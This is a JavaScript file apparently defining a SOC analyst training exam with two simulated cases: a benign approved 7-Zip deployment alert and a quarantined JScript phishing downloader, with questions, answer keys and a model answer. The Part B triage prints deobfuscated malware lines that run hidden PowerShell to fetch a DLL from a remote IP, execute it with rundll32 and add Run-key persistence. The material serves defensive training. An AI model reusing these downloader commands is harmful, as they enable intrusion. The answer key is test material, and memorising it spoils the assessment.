/* Course 9 — timed assessment (exam-c9): one EDR alert investigation plus one sample triage. Simulated EDR console exports; fictional data, documentation address ranges, fictional hashes. */
window.SOC = window.SOC || {};
(function (S) {
  S.exams = S.exams || {};
  S.exams.c9 = { kind: "lab", lab: "exam-c9", mins: 45,
    intro: "Forty-five minutes. <b>Part A:</b> an EDR alert on an IT workstation. <b>Part B:</b> a quarantined file on a sales laptop that you triage statically and from a sandbox report. Pass requires a <b>correct verdict and the correct response for each, including the decision not to isolate where that is right</b>, the key IOCs from the sample, and no harmful action. The console views are simulated exports, not a live EDR." };

  S.labs.push({ id: "exam-c9", area: "edr", exam: true, examFor: "c9", title: "C9 assessment: EDR alert and sample triage", mins: 45, noVerdict: true, noCrit: true,
    brief: `<p><b>Part A</b> · EDR alert <code>PowerShell download cradle with execution-policy bypass</code> · <b>CV-IT-WS04</b> (IT workstation) · user <b>j.berg</b> (server administrator) · 5 Dec 2026 10:31 UTC · severity Medium · action: detected only.</p>
<p><b>Part B</b> · EDR alert <code>Malicious script file</code> · <b>CV-SAL-LT09</b> (sales laptop) · user <b>r.diaz</b> · 10:02 UTC · action: quarantined on write.</p>
<p><b>Playbook</b> · L1 may isolate a <i>workstation</i> when execution or active C2 is evidenced. L1 may close malware-on-disk without execution after blocking the hash and source and checking estate prevalence. Approved changes are in the IT change calendar.</p>`,
    artifacts: [
      { n: "A — alert and process tree (CV-IT-WS04)", lines: [
        "Detection: PowerShell download cradle with execution-policy bypass · first activity 10:31:07 · severity Medium",
        "10:29:40  explorer.exe (j.berg)  →  powershell_ise.exe",
        "10:31:07  powershell_ise.exe  →  powershell.exe -ExecutionPolicy Bypass -File \\\\cv-fs01\\it$\\deploy\\Install-7zip.ps1",
        "10:31:09  powershell.exe  network  GET https://www.7-zip.org/a/7z2408-x64.msi  (TLS, 1.9 MB)",
        "10:31:12  powershell.exe  file write  C:\\Windows\\Temp\\7z2408-x64.msi",
        "10:31:13  powershell.exe  →  msiexec.exe /i C:\\Windows\\Temp\\7z2408-x64.msi /qn",
        "10:31:31  msiexec.exe  file write  C:\\Program Files\\7-Zip\\7z.exe"] },
      { n: "A — file and context", lines: [
        "7z2408-x64.msi  signer: Igor Pavlov (valid)  ·  VT 0/72  ·  prevalence in estate: 212 devices since 2 Dec",
        "Install-7zip.ps1  path \\\\cv-fs01\\it$\\deploy (IT share, write access: IT admins)  ·  last modified 2 Dec by j.berg",
        "IT change calendar: CHG-2240 · owner j.berg · “Upgrade 7-Zip to 24.08 on IT and finance workstations via deploy script” · 2–6 Dec 2026 · approved",
        "j.berg logon to CV-IT-WS04: 08:02 interactive (type 2), badge-in 07:58",
        "Device timeline 09:30–11:30: no other alerts, no new services or tasks, no unusual connections"] },
      { n: "B — quarantine and device timeline (CV-SAL-LT09)", lines: [
        "10:01:58  msedge.exe (r.diaz)  file write  C:\\Users\\r.diaz\\Downloads\\Shipping_Label_7731.zip  (from hxxp://parcel-track-now.example/l/7731)",
        "10:02:03  explorer.exe  ZIP extracted  →  Shipping_Label_7731.js",
        "10:02:05  EDR  Malicious script file  →  Shipping_Label_7731.js quarantined (SHA-256 153e82fd…ad424ba)",
        "10:02:05–11:30  no wscript.exe / cscript.exe / powershell.exe / rundll32.exe process events on this device",
        "10:02:05–11:30  no connections to 198.51.100.140; no new Run keys, services or tasks",
        "Prevalence: hash on 1 device · proxy: parcel-track-now.example visited by 1 user (r.diaz) in 7 days"] },
      { n: "B — static triage of Shipping_Label_7731.js", lines: [
        "file: ASCII text, very long lines (JScript)  ·  size 18,224 bytes  ·  SHA-256 153e82fd33b570d0f880992094e95d0824d603e9346d22ae198b06262ad424ba",
        "obfuscation: string array + character-code arithmetic; deobfuscated (CyberChef) excerpts below",
        "var sh = new ActiveXObject(\"WScript.Shell\");",
        "var u = \"http://198.51.100.140/gate/ld.php?id=\" + rnd;",
        "sh.Run(\"powershell -w hidden -c iwr \" + u + \" -OutFile $env:APPDATA\\\\upd.dll\", 0);",
        "sh.Run(\"rundll32 \" + appdata + \"\\\\upd.dll,DllRegisterServer\", 0);",
        "sh.RegWrite(\"HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\OneDriveSync\", \"rundll32 ...upd.dll,DllRegisterServer\");"] },
      { n: "B — sandbox report (simulated, public community run)", lines: [
        "verdict: malicious (score 88/100) · family tag: generic JS downloader",
        "process: wscript.exe Shipping_Label_7731.js → powershell.exe -w hidden … → rundll32.exe upd.dll,DllRegisterServer",
        "network: HTTP GET 198.51.100.140/gate/ld.php?id=… → 200, 412 KB (PE DLL)",
        "network: TLS to 192.0.2.140:443 (SNI api.metric-sync.example) every ~120 s after rundll32 starts",
        "files: %APPDATA%\\upd.dll  SHA-256 b7e2d94c1a0f83e6d5c4b3a29180f7e6d5c4b3a2918f0e7d6c5b4a3928170f6e",
        "registry: HKCU\\…\\Run\\OneDriveSync = rundll32 …\\upd.dll,DllRegisterServer"] }],
    qs: [
      { id: "vA", q: "Part A — verdict for the CV-IT-WS04 alert", type: "mcq", o: ["True positive — malicious PowerShell download, active compromise", "Benign true positive — the rule fired correctly on approved admin activity (CHG-2240: signed 7-Zip installer from the official site via the IT deploy script)", "False positive — PowerShell never ran", "Undetermined"], a: 1, why: "The detection logic was right, the behaviour real, and it is approved and verified by signer, source, prevalence and ticket." },
      { id: "rA", q: "Part A — response", type: "mcq", o: ["Isolate CV-IT-WS04 and reset j.berg's password", "Close as benign with the deciding evidence (CHG-2240, signer, official source, prevalence); no isolation; suggest the IT deploy script be excluded narrowly (script path + signer) during the change window", "Block 7-Zip's hash estate-wide", "Escalate as a critical incident"], a: 1, why: "No containment for approved activity; a narrow, time-boxed tuning suggestion." },
      { id: "vB", q: "Part B — verdict for Shipping_Label_7731.js", type: "mcq", o: ["Benign — it was quarantined", "Malicious — a JScript downloader (WScript.Shell → hidden PowerShell download → rundll32 DLL with Run-key persistence)", "Suspicious — obfuscation alone is not enough", "Undetermined"], a: 1, why: "The deobfuscated code itself shows downloader behaviour, and the sandbox confirms it." },
      { id: "xB", q: "Part B — did it execute on CV-SAL-LT09?", type: "mcq", o: ["Yes — the sandbox shows rundll32 running", "No — quarantined on write at 10:02:05; no script host, PowerShell or rundll32 events and no C2 connections on the device afterwards", "Unknown — cannot tell", "Yes — the ZIP was extracted"], a: 1, why: "The sandbox shows what it would do, not what happened on the laptop; the device timeline shows no execution." },
      { id: "rB", q: "Part B — response", type: "mcq", o: ["Isolate the laptop and escalate as an active infection", "Do not isolate: confirm quarantine; block the hash, the download URL/domain, 198.51.100.140 and the second-stage indicators; confirm prevalence (1 device, 1 user); tell r.diaz; close per playbook with a note", "Do nothing — the EDR handled it", "Reimage the laptop"], a: 1, why: "No execution → no isolation; block and hunt the indicators and document the residual risk." },
      { id: "iB", q: "Part B — which IOCs belong in the report? (select all)", type: "multi", o: ["hxxp://198.51.100[.]140/gate/ld.php", "parcel-track-now[.]example", "SHA-256 153e82fd…ad424ba (the .js)", "api.metric-sync[.]example / 192.0.2[.]140 (C2 seen in sandbox)", "www.7-zip.org", "Run value OneDriveSync", "CV-SAL-LT09"], a: [0, 1, 2, 3, 5], why: "Download, delivery, sample, C2 and persistence artefacts. 7-zip.org is Part A's legitimate source; the laptop is an affected asset." }],
    overcall: { vA: 0, rA: [0, 2, 3], vB: 0, xB: 0, rB: [0, 2, 3] },
    groups: [{ n: "Part A verdict", q: "vA", k: "a" }, { n: "Part A response (no isolation)", q: "rA" }, { n: "Part B verdict", q: "vB", k: "b" }, { n: "Part B execution status", q: "xB", k: "bx" }, { n: "Part B response (no isolation)", q: "rB" }, { n: "Part B IOCs", q: "iB" }, { n: "No harmful action", nocrit: true }],
    key: [
      { a: "A — file and context", m: "CHG-2240", g: "a", why: "The approving change ticket" },
      { a: "A — file and context", m: "signer: Igor Pavlov", g: "a", why: "The signed installer with estate prevalence" },
      { a: "B — static triage of Shipping_Label_7731.js", m: "WScript\\.Shell|sh\\.Run|RegWrite", g: "b", why: "Deobfuscated downloader code" },
      { a: "B — sandbox report (simulated, public community run)", m: "process: wscript", g: "b", why: "Sandbox behaviour chain" },
      { a: "B — quarantine and device timeline (CV-SAL-LT09)", m: "no wscript|no connections", g: "bx", why: "Absence of execution on the device" }],
    ents: ["CV-IT-WS04", "CHG-2240", "CV-SAL-LT09", "198.51.100.140"],
    model: `<p><b>Part A — benign true positive, no isolation.</b> The rule fired correctly: at 10:31:07 j.berg ran <code>Install-7zip.ps1</code> from the IT deploy share with <code>-ExecutionPolicy Bypass</code>; it downloaded <code>7z2408-x64.msi</code> from the official 7-zip.org site, signed by Igor Pavlov, already on 212 devices, and installed it silently. This is CHG-2240 (approved, owner j.berg, 2–6 Dec). Device timeline shows nothing else unusual. Close with these facts; suggest a narrow exclusion (that script path on the IT share with that signer) for the change window only.</p>
<p><b>Part B — malicious, not executed, no isolation.</b> Shipping_Label_7731.js (SHA-256 153e82fd…ad424ba) is an obfuscated JScript downloader: WScript.Shell runs hidden PowerShell to fetch <code>hxxp://198.51.100[.]140/gate/ld.php</code> into %APPDATA%\\upd.dll, runs it with rundll32 and persists via HKCU Run <i>OneDriveSync</i>; the sandbox confirms the chain and shows C2 to <code>api.metric-sync[.]example</code> (192.0.2[.]140) every ~120 s. On the laptop it was <b>quarantined on write at 10:02:05</b>; afterwards there are no script-host, PowerShell or rundll32 events, no C2 connections and no persistence — no execution. Delivered by browser download from <code>parcel-track-now[.]example</code> (1 user, 1 device). Actions: block the hash, URL/domain, 198.51.100.140, the C2 and upd.dll hash; tell r.diaz; close per playbook with a 24 h watch. Note: the C2 matches the C4 incident's infrastructure — mention it for Tier 2's campaign tracking.</p>`,
    pitfalls: "Isolating the IT workstation because the detection name sounds bad; blocking 7-Zip; treating the sandbox's rundll32 as proof of execution on the laptop; isolating the laptop despite no execution; listing 7-zip.org or the laptop itself as IOCs." });
})(window.SOC);
